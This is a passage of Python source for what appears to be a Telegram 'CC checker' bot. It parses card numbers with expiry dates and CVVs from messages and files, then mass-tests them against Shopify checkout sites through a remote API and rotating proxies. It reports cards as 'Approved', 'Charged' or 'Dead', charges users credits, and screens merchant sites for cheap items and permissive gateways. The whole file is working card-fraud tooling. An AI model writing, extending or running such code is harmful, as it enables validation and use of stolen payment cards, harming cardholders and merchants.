                await process_single_card_mtxt(session_id, cc_formatted, cc_num, session['user_id'], context, user_obj, reply_to_id)
            except asyncio.CancelledError:
                return

    tasks = []
    for cc_formatted, cc_num in cards:
        if MTXT_SESSIONS.get(session_id, {}).get('status') == "STOPPED":
            break
        t = asyncio.create_task(worker(cc_formatted, cc_num))
        tasks.append(t)
        session['tasks'].append(t)

    if tasks:
        await asyncio.gather(*tasks, return_exceptions=True)

    session = MTXT_SESSIONS.get(session_id)
    if session and session['status'] != "STOPPED":
        session['status'] = "FINISHED"
        await update_progress_message(context, session_id)


@force_join
@maintenance_check('mtxt')
async def mtxt_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_id = user.id
    if await is_banned_user(user_id):
        await update.message.reply_text(banned_user_message(), parse_mode="HTML")
        return
    user_data = db.get_user(user_id)
    if not user_data or not user_data.get('is_verified'):
        await update.message.reply_text("⚠️ You need to register and verify first! Use /register")
        return

    for sid, sess in MTXT_SESSIONS.items():
        if sess['user_id'] == user_id and sess['status'] == "CHECKING":
            await update.message.reply_text(
                f"<b>⚠️ Alert: Check in Progress</b>\n\n<b>Session ID:</b> <code>{sid}</code>\nUse /stop first.",
                parse_mode="HTML"
            )
            return

    raw_text = ""
    if context.args:
        raw_text += " ".join(context.args) + " "
    if update.message.reply_to_message:
        r = update.message.reply_to_message
        raw_text += (r.text or r.caption or "") + " "

    document = None
    if update.message.reply_to_message and update.message.reply_to_message.document:
        document = update.message.reply_to_message.document
    elif update.message.document:
        document = update.message.document

    if document:
        if document.file_size > 2 * 1024 * 1024:
            await update.message.reply_text("<b>❌ File too large. Max 2MB.</b>", parse_mode="HTML")
            return
        try:
            file = await context.bot.get_file(document)
            byte_content = await file.download_as_bytearray()
            raw_text += byte_content.decode('utf-8', errors='ignore')
        except Exception as e:
            await update.message.reply_text(f"<b>❌ Error reading file: {html.escape(str(e))}</b>", parse_mode="HTML")
            return

    if not raw_text.strip():
        await update.message.reply_text("<b>❌ No cards found.</b>", parse_mode="HTML")
        return

    extracted_cards = extract_cards_from_text(raw_text)
    if not extracted_cards:
        await update.message.reply_text("<b>❌ No valid card formats found.</b>", parse_mode="HTML")
        return

    valid_cards = []
    expired_count = 0
    invalid_luhn_count = 0
    for card_string in extracted_cards:
        parts = card_string.split('|')
        if len(parts) != 4:
            continue
        cc, mm, yy, cvv = parts
        if not luhn_check(cc):
            invalid_luhn_count += 1
            continue
        if is_expired(mm, yy):
            expired_count += 1
            continue
        valid_cards.append((card_string, cc))

    total_cards = len(valid_cards)
    if total_cards == 0:
        await update.message.reply_text(
            f"<b>❌ No valid cards. Filtered {invalid_luhn_count} Luhn & {expired_count} Expired.</b>",
            parse_mode="HTML"
        )
        return

    session_id = "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
    MTXT_SESSIONS[session_id] = {
        "status": "CHECKING",
        "chat_id": update.effective_chat.id,
        "user_id": user_id,
        "msg_id": None,
        "total": total_cards,
        "checked": 0,
        "approved": 0,
        "charged": 0,
        "dead": 0,
        "errors": 0,
        "start_time": time.time(),
        "tasks": []
    }

    dev_link = f'<a href="{DEV_LINK}">{DEV_NAME}</a>'
    temp_msg = await update.message.reply_text(
        f"<b>𝗚𝗮𝘁𝗲𝘄𝗮𝘆 ➥</b> <b>𝗦𝗵𝗼𝗽𝗶𝗳𝘆</b>\n"
        f"<b>𝗦𝘁𝗮𝘁𝘂𝘀 ➥</b> <b>𝗖𝗵𝗲𝗰𝗸𝗶𝗻𝗴 🔄</b>\n"
        f"<b>𝗖𝗵𝗲𝗰𝗸𝗲𝗱 ➥</b> <b>0/{total_cards}</b>\n"
        f"<b>𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ➥</b> <b>0 ✅</b>\n"
        f"<b>𝗖𝗵𝗮𝗿𝗴𝗲𝗱 ➥</b> <b>0 🔥</b>\n"
        f"<b>𝗗𝗲𝗮𝗱 ➥</b> <b>0 ❌</b>\n"
        f"<b>𝗘𝗿𝗿𝗼𝗿𝘀 ➥</b> <b>0 ⚠️</b>\n"
        f"<b>𝗧𝗶𝗺𝗲 ➥</b> <b>0s</b>\n"
        f"<b>𝗗𝗲𝘃 ➥</b> <b>{dev_link} ☘️</b>\n"
        f"<b>𝗦𝗲𝘀𝘀𝗶𝗼𝗻 𝗜𝗗 ➥</b> <b>{session_id}</b>",
        parse_mode="HTML"
    )
    MTXT_SESSIONS[session_id]['msg_id'] = temp_msg.message_id
    asyncio.create_task(run_mass_checker(context, session_id, valid_cards, user, update.message.message_id))


@force_join
@maintenance_check('stop')
async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if await is_banned_user(user_id):
        await update.message.reply_text(banned_user_message(), parse_mode="HTML")
        return

    dev_link = f'<a href="{DEV_LINK}">{DEV_NAME}</a>'
    session_id, session_data = None, None
    for sid, sess in MTXT_SESSIONS.items():
        if sess['user_id'] == user_id and sess['status'] == "CHECKING":
            session_id, session_data = sid, sess
            break

    if not session_data:
        await update.message.reply_text(
            f"<b>⚠️ No Active Check Found</b>\n\nUse <code>/mtxt</code> to start a new check.\n𝗗𝗲𝘃 ➵ {dev_link}",
            parse_mode="HTML"
        )
        return

    session_data['status'] = "STOPPED"
    cancelled_count = 0
    for t in session_data.get('tasks', []):
        if not t.done():
            t.cancel()
            cancelled_count += 1

    try:
        await update_progress_message(context, session_id)
    except Exception as e:
        logger.error(f"Error updating stop message: {e}")

    await update.message.reply_text(
        f"<b>🛑 Stopped Successfully</b>\n\n"
        f"<b>Session ID:</b> <code>{session_id}</code>\n"
        f"<b>Cancelled Tasks:</b> <code>{cancelled_count}</code>\n"
        f"𝗗𝗲𝘃 ➵ {dev_link}",
        parse_mode="HTML"
    )


async def parse_card_input(text: str) -> tuple:
    loop = asyncio.get_running_loop()
    patterns = [
        r'(\d{13,19})[\|/: ]+(\d{1,2})[\|/: ]+(\d{2,4})[\|/: ]+(\d{3,4})',
        r'(\d{4})[-\s](\d{4})[-\s](\d{4})[-\s](\d{4})[-\s](\d{1,2})[-\s](\d{2,4})[-\s](\d{3,4})',
    ]

    def _parse():
        for pattern in patterns:
            match = re.search(pattern, text)
            if match:
                g = match.groups()
                if len(g) == 4:
                    return g[0], g[1].zfill(2), (g[2] if len(g[2]) == 4 else f"20{g[2]}"), g[3]
                if len(g) == 7:
                    return "".join(g[:4]), g[4].zfill(2), (g[5] if len(g[5]) == 4 else f"20{g[5]}"), g[6]
        return None, None, None, None

    return await loop.run_in_executor(executor, _parse)


def extract_multiple_ccs(text: str) -> list:
    pattern = r'(\d{13,19})[\|/: ]+(\d{1,2})[\|/: ]+(\d{2,4})[\|/: ]+(\d{3,4})'
    ccs = []
    seen = set()
    for line in text.splitlines():
        for card, month, year, cvv in re.findall(pattern, line.strip()):
            year = year if len(year) == 4 else f"20{year}"
            item = f"{card}|{month.zfill(2)}|{year}|{cvv}"
            if item not in seen:
                seen.add(item)
                ccs.append(item)
    return ccs


async def get_bin_info(bin_code: str) -> dict:
    session = _get_mtxt_http_session()
    try:
        async with session.get(f"https://bins.antipublic.cc/bins/{bin_code}", timeout=aiohttp.ClientTimeout(total=5)) as resp:
            if resp.status == 200:
                data = await resp.json(content_type=None)
                return {
                    'brand': data.get('brand', 'N/A'),
                    'type': data.get('type', 'N/A'),
                    'level': data.get('level', 'N/A'),
                    'bank': data.get('bank', 'N/A'),
                    'country': data.get('country_name', 'N/A'),
                    'country_emoji': data.get('country_flag', '🏳️')
                }
    except Exception:
        pass
    try:
        async with session.get(f"https://lookup.binlist.net/{bin_code}", timeout=aiohttp.ClientTimeout(total=5)) as resp:
            if resp.status == 200:
                data = await resp.json(content_type=None)
                country_info = data.get('country', {}) or {}
                return {
                    'brand': str(data.get('scheme', 'N/A')).upper(),
                    'type': data.get('type', 'N/A'),
                    'level': data.get('brand', 'N/A'),
                    'bank': (data.get('bank', {}) or {}).get('name', 'N/A'),
                    'country': country_info.get('name', 'N/A'),
                    'country_emoji': country_info.get('emoji', '🏳️')
                }
    except Exception:
        pass
    return {'brand': 'N/A', 'type': 'N/A', 'level': 'N/A', 'bank': 'N/A', 'country': 'N/A', 'country_emoji': '🏳️'}


def get_status_from_response(response_data: dict) -> dict:
    response_text = str(response_data.get('Response', '')).lower()
    status_str = str(response_data.get('Status', 'false')).lower()

    declined_patterns = [
        'declined', 'card_declined', 'generic_error', 'authorization_error',
        'authentication_failed', 'payments_credit_card_base_expired', 'do_not_honor',
        'pick_up_card', 'pickup_card', 'stolen_card', 'lost_card', 'incorrect_number',
        'expired_card', 'processing_error', 'fraudulent', 'fraud_suspected',
        'invalid_payment_error'
    ]
    if any(p in response_text for p in declined_patterns):
        return {"status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱", "emoji": "❌", "response": response_data.get('Response', 'DECLINED')}

    approved_patterns = [
        '3d_authentication', '3ds', '3d', 'authentication', '3d secure',
        'otp', 'cvv live', 'incorrect_cvc', 'insufficient_funds'
    ]
    if any(p in response_text for p in approved_patterns):
        return {"status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱", "emoji": "✅", "response": response_data.get('Response', 'APPROVED')}

    if any(p in response_text for p in RETRY_ERRORS):
        return {"status": "𝗘𝗿𝗿𝗼𝗿", "emoji": "⚠️", "response": response_data.get('Response', 'ERROR')}

    charged_patterns = [
        'thank you', 'order_placed', 'order_paid', 'order_successful',
        'order completed', 'charged', 'successfully paid', 'payment successful'
    ]
    if any(p in response_text for p in charged_patterns) or status_str == 'true':
        return {"status": "𝗖𝗵𝗮𝗿𝗴𝗲𝗱", "emoji": "🔥", "response": response_data.get('Response', 'CHARGED')}

    return {"status": "𝗨𝗻𝗸𝗻𝗼𝘄𝗻", "emoji": "⚠️", "response": response_data.get('Response', 'UNKNOWN')}


async def check_cc_with_retry(site: str, card_formatted: str, max_retries: int = 3):
    retry_count = 0
    last_response = None

    while retry_count < max_retries:
        try:
            proxy = random.choice(HARDCODED_PROXIES) if HARDCODED_PROXIES else ""
            if proxy.startswith("http://"):
                proxy = proxy[7:]
            current_api = random.choice(API_URLS)
            api_url = f"{current_api}/shopii?cc={card_formatted}&site={site}&proxy={proxy}"

            async with API_SEMAPHORE:
                session = _get_mtxt_http_session()
                proxy_url = f"http://{proxy}" if proxy else None
                async with session.get(api_url, proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=30)) as resp:
                    if resp.status == 200:
                        response_data = await resp.json(content_type=None)
                        last_response = response_data
                        response_text = str(response_data.get('Response', '')).lower()
                        if any(err in response_text for err in RETRY_ERRORS):
                            retry_count += 1
                            await asyncio.sleep(1 * retry_count)
                            continue
                        return response_data, True
                    return {"Gateway": "Shopify", "Price": "", "Response": f"HTTP {resp.status}", "Status": "false", "cc": card_formatted, "Retries": retry_count}, False
        except asyncio.TimeoutError:
            last_response = {"Gateway": "Shopify", "Price": "", "Response": "Request Timeout - Retry", "Status": "false", "cc": card_formatted, "Retries": retry_count}
        except aiohttp.ClientProxyConnectionError:
            last_response = {"Gateway": "Shopify", "Price": "", "Response": "Proxy Connection Failed", "Status": "false", "cc": card_formatted, "Retries": retry_count}
        except aiohttp.ClientConnectorError:
            last_response = {"Gateway": "Shopify", "Price": "", "Response": "Connection Failed", "Status": "false", "cc": card_formatted, "Retries": retry_count}
        except Exception as e:
            last_response = {"Gateway": "Shopify", "Price": "", "Response": f"API Error: {str(e)[:50]}", "Status": "false", "cc": card_formatted, "Retries": retry_count}
        retry_count += 1
        await asyncio.sleep(1 * retry_count)

    return last_response or {"Gateway": "Shopify", "Price": "", "Response": "Max retries exceeded", "Status": "false", "cc": card_formatted, "Retries": max_retries}, False


async def update_loading_message(message, step: int):
    progress_bars = [
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▱ 0%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰ 10%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰ 20%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰▰ 30%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰▰▰ 40%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰▰▰▰ 50%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰▰▰▰▰ 60%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰▰▰▰▰▰ 70%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰▰▰▰▰▰▰ 80%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰▰▰▰▰▰▰▰ 90%</pre>",
        "<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▰▰▰▰▰▰▰▰▰▰ 100%</pre>",
    ]
    try:
        if 0 <= step < len(progress_bars):
            await message.edit_text(progress_bars[step], parse_mode='HTML')
    except Exception:
        pass


def format_mass_response(results, total_cards, current_count, gateway, price):
    approved = sum(1 for r in results if r['status'] == '𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱')
    charged = sum(1 for r in results if r['status'] == '𝗖𝗵𝗮𝗿𝗴𝗲𝗱')
    declined = sum(1 for r in results if r['status'] == '𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱')
    dead = sum(1 for r in results if r['status'] == '𝗘𝗿𝗿𝗼𝗿')

    response = f"""
┏━━━━━━━⍟
┃ <strong>𝗠𝗮𝘀𝘀 𝗖𝗼𝗼𝗸𝗶𝗻𝗴 𝗥𝗲𝘀𝘂𝗹𝘁𝘀</strong> 🔥
┗━━━━━━━━━━━⊛

[<a href="{BULLET_GROUP_LINK}">♽</a>] <strong>𝗧𝗼𝘁𝗮𝗹</strong> ➥ {current_count}/{total_cards}
[<a href="{BULLET_GROUP_LINK}">♽</a>] <strong>𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱</strong> ➥ {approved}
[<a href="{BULLET_GROUP_LINK}">♽</a>] <strong>𝗖𝗵𝗮𝗿𝗴𝗲𝗱</strong> ➥ {charged}
[<a href="{BULLET_GROUP_LINK}">♽</a>] <strong>𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱</strong> ➥ {declined}
[<a href="{BULLET_GROUP_LINK}">♽</a>] <strong>𝗘𝗿𝗿𝗼𝗿𝘀</strong> ➥ {dead}
[<a href="{BULLET_GROUP_LINK}">♽</a>] <strong>𝗚𝗮𝘁𝗲𝘄𝗮𝘆</strong> ➥ {html.escape(str(gateway))} [{html.escape(str(price))}$]

━━━━━━━━━━━━━━━━━━━
"""
    for r in results:
        response += f"<code>{r['cc']}</code>\n{r['status']} {r['emoji']} - {html.escape(str(r['response']))}\n━━━━━━━━━━━━━━━━━━━\n"
    response += f"\n[<a href='{BULLET_GROUP_LINK}'>♽</a>] <strong>𝗗𝗲𝘃</strong> ➥ <a href='{BULLET_GROUP_LINK}'> 𝙒𝙞𝙯 𝙏𝙚𝙖𝙢 ☘️</a>"
    return response


@force_join
@maintenance_check('hf')
async def hf(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if await is_banned_user(user.id):
        await update.message.reply_text(banned_user_message(), parse_mode="HTML")
        return
    user_data = db.get_user(user.id)
    if not user_data or not user_data.get('is_verified'):
        await update.message.reply_text("⚠️ You need to register and verify first! Use /register")
        return

    ccs_text = ' '.join(context.args) if context.args else (
        update.message.reply_to_message.text if update.message.reply_to_message else None
    )
    if not ccs_text:
        await update.message.reply_text("❌ Example: /hf 4533477771780671|04|31|698")
        return

    card, month, year, cvv = await parse_card_input(ccs_text)
    if not card:
        await update.message.reply_text("❌ Invalid card format. Use: CARD|MONTH|YEAR|CVV")
        return

    if user.id not in OWNER_IDS and not db.is_premium(user.id):
        if int(user_data.get('credits', 0)) < 1:
            await update.message.reply_text("❌ Insufficient credits! Use /claim to get daily credits.")
            return
        db.update_credits(user.id, int(user_data.get('credits', 0)) - 1)

    site_to_use = random.choice(SITES) if SITES else ""
    loading_msg = await update.message.reply_text("<pre>𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝘾𝘾 𝘾𝙝𝙚𝙘𝙠... \n▱ 0%</pre>", parse_mode='HTML')
    start_time = datetime.now()

    api_task = asyncio.create_task(check_cc_with_retry(site_to_use, f"{card}|{month}|{year}|{cvv}", max_retries=3))
    for step in range(1, 10):
        await asyncio.sleep(0.1)
        if api_task.done():
            break
        await update_loading_message(loading_msg, step)

    api_response, success = await api_task
    await update_loading_message(loading_msg, 10)
    try:
        await loading_msg.delete()
    except Exception:
        pass

    time_taken = round((datetime.now() - start_time).total_seconds(), 2)
    status_info = get_status_from_response(api_response)
    bin_info = await get_bin_info(card[:6])
    escaped_user_name = html.escape(user.username or user.first_name or "User")
    gateway_display = html.escape(str(api_response.get('Gateway') or "Shopify Payments"))
    amount_display = f"${api_response.get('Price')}" if api_response.get('Price') else "N/A"
    msg_display = html.escape(str(status_info["response"]))

    await update.message.reply_text(
        f"""
┣━━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [/hf 𝘾𝙝𝙚𝙘𝙠𝙚𝙙{get_dots_bullet()}] ━━┫
━━━━━━━━━━━━━━━━━━━━━━
[{get_small_bullet()}] 𝗖𝗮𝗿𝗱: <code>{card}|{month}|{year}|{cvv}</code>
[{get_small_bullet()}] 𝗚𝗮𝘁𝗲𝘄𝗮𝘆: {gateway_display}
[{get_small_bullet()}] 𝗣𝗿𝗶𝗰𝗲: {amount_display}
[{get_small_bullet()}] 𝗦𝘁𝗮𝘁𝘂𝘀: {status_info["status"]} {status_info["emoji"]}
[{get_small_bullet()}] 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲: {msg_display}
━━━━━━━━━━━━━━━━━━━━━━
[{get_small_bullet()}] 𝗕𝗶𝗻: {card[:6]}
[{get_small_bullet()}] 𝗜𝗻𝗳𝗼: {bin_info['brand']} - {bin_info['type']} - {bin_info['level']}
[{get_small_bullet()}] 𝗕𝗮𝗻𝗸: {bin_info['bank']}
[{get_small_bullet()}] 𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {bin_info['country']} - {bin_info['country_emoji']}
━━━━━━━━━━━━━━━━━━━━━━
[{get_small_bullet()}] 𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗕𝘆: <a href="tg://user?id={user.id}">{escaped_user_name}</a>
[{get_small_bullet()}] 𝗗𝗲𝘃 : [{get_bullet_link()}] ☘️
━━━━━━━━━━━━━━━━━━━━━━
[{get_small_bullet()}] 𝗧/𝘁: [{time_taken}sec] | 𝗣/𝘅: [{'✅' if success else '⚠️'} 🌥] | 𝗥𝗲𝘁𝗿𝗶𝗲𝘀: [{api_response.get('Retries', 0)}]
""",
        parse_mode='HTML'
    )


@force_join
@maintenance_check('mhf')
async def mhf(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if await is_banned_user(user.id):
        await update.message.reply_text(banned_user_message(), parse_mode="HTML")
        return
    user_data = db.get_user(user.id)
    if not user_data or not user_data.get('is_verified'):
        await update.message.reply_text("⚠️ You need to register and verify first! Use /register")
        return

    ccs_text = ' '.join(context.args) if context.args else (
        update.message.reply_to_message.text if update.message.reply_to_message else None
    )
    if not ccs_text:
        await update.message.reply_text("❌ Example: /mhf 4533477771780671|04|31|698")
        return

    loop = asyncio.get_running_loop()
    ccs = await loop.run_in_executor(executor, extract_multiple_ccs, ccs_text)
    if not ccs:
        await update.message.reply_text("❌ No valid CCs found. Use: CARD|MONTH|YEAR|CVV")
        return

    max_limit = 45
    if len(ccs) > max_limit:
        ccs = ccs[:max_limit]
        await update.message.reply_text(f"⚠️ Limited to {max_limit} cards.")

    total_cost = len(ccs)
    if user.id not in OWNER_IDS and not db.is_premium(user.id):
        if int(user_data.get('credits', 0)) < total_cost:
            await update.message.reply_text(f"❌ Insufficient credits! Need {total_cost}, have {format_credits(int(user_data.get('credits', 0)))}.")
            return

    processing_msg = await update.message.reply_text("𝗠𝗮𝘀𝘀 𝗖𝗼𝗼𝗸𝗶𝗻𝗴 𝗜𝗻𝗶𝘁𝗶𝗮𝘁𝗲𝗱 🔥\n\n𝗣𝗹𝗲𝗮𝘀𝗲 𝗪𝗮𝗶𝘁...", parse_mode='HTML')

    async def process_mass_check():
        results = []
        total_cards = len(ccs)
        start_time_val = time.time()
        gateway, price = "Shopify Payments", "0.00"

        for index, cc in enumerate(ccs):
            site_to_use = random.choice(SITES) if SITES else ""
            try:
                api_response, _ = await check_cc_with_retry(site_to_use, cc, max_retries=2)
            except Exception:
                api_response = {"Gateway": "Shopify", "Price": "", "Response": "Async Error", "Status": "false", "cc": cc}

            status_info = get_status_from_response(api_response)
            gateway = api_response.get('Gateway') or gateway
            price = api_response.get('Price') or price

            results.append({
                'cc': cc,
                'response': status_info['response'],
                'status': status_info['status'],
                'emoji': status_info['emoji'],
                'gateway': gateway,
                'price': price
            })
            try:
                await processing_msg.edit_text(
                    format_mass_response(results, total_cards, index + 1, gateway, price),
                    parse_mode='HTML'
                )
            except Exception:
                pass
            await asyncio.sleep(0.5)

        if user.id not in OWNER_IDS and not db.is_premium(user.id):
            latest_user = db.get_user(user.id) or user_data
            db.update_credits(user.id, max(0, int(latest_user.get('credits', 0)) - total_cost))

        elapsed = time.time() - start_time_val
        approved = sum(1 for r in results if r['status'] == '𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱')
        charged = sum(1 for r in results if r['status'] == '𝗖𝗵𝗮𝗿𝗴𝗲𝗱')
        declined = sum(1 for r in results if r['status'] == '𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱')
        dead = sum(1 for r in results if r['status'] == '𝗘𝗿𝗿𝗼𝗿')

        final_response = (
            f"┏━━━━━━━⍟\n┃ <strong>𝗠𝗮𝘀𝘀 𝗖𝗼𝗼𝗸𝗶𝗻𝗴 𝗖𝗼𝗺𝗽𝗹𝗲𝘁𝗲𝗱!</strong> 🔥\n┗━━━━━━━━━━━⊛\n\n"
            f"𝗧𝗼𝘁𝗮𝗹 ➥ {total_cards} | 𝗧𝗶𝗺𝗲 ➥ {elapsed:.2f}s | 𝗚𝗮𝘁𝗲 ➥ {html.escape(str(gateway))} [{html.escape(str(price))}$]\n"
            f"𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ➥ {approved} ✅ | 𝗖𝗵𝗮𝗿𝗴𝗲𝗱 ➥ {charged} 🔥 | 𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ➥ {declined} ❌ | 𝗘𝗿𝗿𝗼𝗿𝘀 ➥ {dead} ⚠️\n\n"
        )
        for r in results:
            final_response += f"<code>{r['cc']}</code>\n{r['status']} {r['emoji']} - {html.escape(str(r['response']))}\n━━━━━━━━━━━━━━━━━━━━\n"
        try:
            await processing_msg.edit_text(final_response[:4090], parse_mode='HTML')
        except Exception:
            pass

    asyncio.create_task(process_mass_check())


broadcast_task = None


async def broadcast_worker(bot, status_msg, user_ids, message, context):
    sent = blocked = errors = processed = 0
    total = len(user_ids)
    lock = asyncio.Lock()
    sem = asyncio.Semaphore(25)

    async def send_to_user(uid):
        nonlocal sent, blocked, errors, processed
        async with sem:
            try:
                if isinstance(message, str):
                    await bot.send_message(chat_id=uid, text=message)
                else:
                    await message.copy(chat_id=uid)
                async with lock:
                    sent += 1
            except Exception as e:
                err = str(e).lower()
                if any(x in err for x in ['forbidden', 'blocked', 'chat not found', 'deactivated', 'kicked']):
                    async with lock:
                        blocked += 1
                elif 'retry after' in err or 'flood' in err:
                    nums = re.findall(r'\d+', err)
                    await asyncio.sleep(int(nums[0]) if nums else 5)
                    try:
                        if isinstance(message, str):
                            await bot.send_message(chat_id=uid, text=message)
                        else:
                            await message.copy(chat_id=uid)
                        async with lock:
                            sent += 1
                    except Exception:
                        async with lock:
                            errors += 1
                else:
                    async with lock:
                        errors += 1
            async with lock:
                processed += 1
                idx = processed
            if idx % 100 == 0 or idx == total:
                try:
                    await status_msg.edit_text(
                        f"📣 Broadcasting...\n👥 Total: {total}\n📨 Sent: {sent}\n🚫 Blocked: {blocked}\n⚠️ Errors: {errors}\n📊 {idx}/{total}"
                    )
                except Exception:
                    pass

    tasks = [asyncio.create_task(send_to_user(uid)) for uid in user_ids]
    if tasks:
        await asyncio.gather(*tasks, return_exceptions=True)

    try:
        await status_msg.edit_text(
            f"✅ Broadcast completed!\n👥 Total: {total}\n📨 Sent: {sent}\n🚫 Blocked: {blocked}\n⚠️ Errors: {errors}"
        )
    except Exception:
        pass
    try:
        firebase_db.reference('/broadcasts/latest').set({
            'message': message if isinstance(message, str) else "📎 Media",
            'total': total, 'sent': sent, 'failed': blocked + errors,
            'blocked': blocked, 'errors': errors,
            'timestamp': datetime.now().isoformat()
        })
    except Exception as e:
        logger.error(f"Failed to save broadcast results: {e}")


@force_join
@maintenance_check('broadcast')
async def broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global broadcast_task
    if update.effective_user.id not in OWNER_IDS:
        await update.message.reply_text("🚫 Only Owner can use this command!")
        return
    if broadcast_task and not broadcast_task.done():
        await update.message.reply_text("⚠️ A broadcast is already running. Please wait.")
        return

    message = None
    if context.args:
        message = " ".join(context.args)
    elif update.message.reply_to_message:
        r = update.message.reply_to_message
        message = r.text or r.caption or r

    if not message:
        await update.message.reply_text("❌ Usage: /broadcast <message> OR reply to a message.")
        return

    user_ids = []
    try:
        users_data = firebase_db.reference('/users').get()
        if isinstance(users_data, dict):
            user_ids = list({int(k) for k, v in users_data.items() if str(k).isdigit() and isinstance(v, dict)})
    except Exception as e:
        logger.error(f"Firebase fetch error: {e}")

    if not user_ids:
        await update.message.reply_text("⚠️ No registered users found in database.")
        return

    status_msg = await update.message.reply_text(f"📣 Broadcast started for {len(user_ids)} users...")
    broadcast_task = asyncio.create_task(broadcast_worker(context.bot, status_msg, user_ids, message, context))
    try:
        await broadcast_task
    finally:
        broadcast_task = None


@force_join
async def check_users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in OWNER_IDS:
        await update.message.reply_text("🚫 Only owner can use this command!")
        return
    user_ids = db.get_all_users()
    if user_ids:
        await update.message.reply_text(
            f"📊 Database Users Report\n\n👥 Total Users: {len(user_ids)}\n📝 First 10: {user_ids[:10]}"
        )
    else:
        await update.message.reply_text("⚠️ No users found in database.")


def extract_domain_from_url(url: str) -> str:
    if url.startswith('http://'):
        url = url.replace('http://', 'https://', 1)
    elif not url.startswith('https://'):
        url = 'https://' + url
    m = re.match(r'(https://[^/]+)', url)
    return m.group(1) if m else url


def extract_urls_from_text(text: str) -> List[str]:
    urls = re.findall(r'https?://(?:[-\w.]|(?:%[\da-fA-F]{2}))+[^\s]*', text)
    cleaned = []
    for u in urls:
        u = u.rstrip('.,;:!?)')
        if u.startswith('http://'):
            u = u.replace('http://', 'https://', 1)
        if u.startswith('https://'):
            cleaned.append(u)
    return cleaned


async def test_site(site_url: str, proxy_index: int = 0, retry_count: int = 0) -> Tuple[bool, str, str]:
    try:
        domain = extract_domain_from_url(site_url)
        proxy = HARDCODED_PROXIES[proxy_index % len(HARDCODED_PROXIES)] if HARDCODED_PROXIES else ""
        if proxy.startswith("http://"):
            proxy = proxy[7:]
        api_url = f"{random.choice(API_URLS)}/shopii?cc=4910149950579116|03|28|106&site={domain}&proxy={proxy}"
        proxy_url = f"http://{proxy}" if proxy else None
        session = _get_mtxt_http_session()
        async with session.get(api_url, proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=45)) as response:
            if response.status >= 500:
                return False, f"Server error: {response.status}", ""
            api_response = await response.json(content_type=None)
            response_text = str(api_response.get("Response", ""))
            price = str(api_response.get("Price", ""))
            gateway = str(api_response.get("Gateway", ""))

            try:
                price_val = float(re.sub(r'[^\d.]', '', price)) if price else 0.0
            except ValueError:
                price_val = 0.0
            if price_val > 20.0:
                return False, f"Price too high: ${price_val}", price
            if gateway and ('authorize.net' in gateway.lower() or ('onerway' in gateway.lower() and 'direct' in gateway.lower())):
                return False, f"Restricted gateway: {gateway}", price
            if any(err in response_text.lower() for err in RETRY_ERRORS):
                return False, response_text, price
            return True, response_text, price
    except Exception as e:
        if retry_count < 2 and HARDCODED_PROXIES:
            return await test_site(site_url, proxy_index + 1, retry_count + 1)
        return False, str(e)[:100], ""


async def test_sites_batch(sites: List[str], progress_callback=None) -> Dict[str, Tuple[bool, str, str]]:
    results = {}
    total = len(sites)
    tested = working = dead = 0
    sem = asyncio.Semaphore(50)

    async def _run(idx, site_url):
        nonlocal tested, working, dead
        async with sem:
            res = await test_site(site_url, idx)
